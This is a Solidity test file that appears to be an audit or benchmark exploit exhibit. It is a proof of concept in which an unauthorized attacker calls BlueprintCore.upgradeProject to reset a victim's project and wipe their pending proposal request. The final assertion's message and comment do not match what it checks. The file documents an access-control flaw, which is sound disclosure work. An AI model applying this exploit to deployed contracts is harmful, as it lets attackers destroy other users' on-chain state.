// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_270_L06_r1 is ExhibitHarness {
    bytes32 victimProjectId = keccak256("victim project");
    address attacker = makeAddr("attacker");
    address victim = makeAddr("victim");

    function _setupVictimProject() private {
        vm.startPrank(victim);
        blueprint.createProjectIDAndProposalRequest(
            victimProjectId, "base64RecParam", "https://server.example.com"
        );
        vm.stopPrank();
    }

    function exploit() internal override {
        _impact("token_decimals", 18);

        // 1) Victim (normal user) creates a project and files a proposal request
        _setupVictimProject();

        // sanity: proposal request is stored
        (, bytes32 storedProposalId,) = blueprint.getProjectInfo(victimProjectId);
        assertTrue(storedProposalId != 0, "setup failed: no proposal request");

        // 2) Attacker, with no authorization, resets the victim's project
        _attacker(attacker);
        bytes memory data = abi.encodeCall(BlueprintCore.upgradeProject, (victimProjectId));
        bool ok = _bypass("anyoneCanResetProject", address(blueprint), data);
        assertTrue(ok, "bypass failed: upgradeProject reverted for attacker");

        // 3) Assert harmful outcome: victim's pending proposal request was wiped
        (, bytes32 wipedProposalId,) = blueprint.getProjectInfo(victimProjectId);
        assertEq(wipedProposalId, 0, "victim proposal request not wiped");

        // project still exists but all in-flight request state is gone
        assertTrue(
            blueprint.getLatestProposalRequestID(victim) != 0,
            "victim's latest request pointer still set"
        );
    }
}
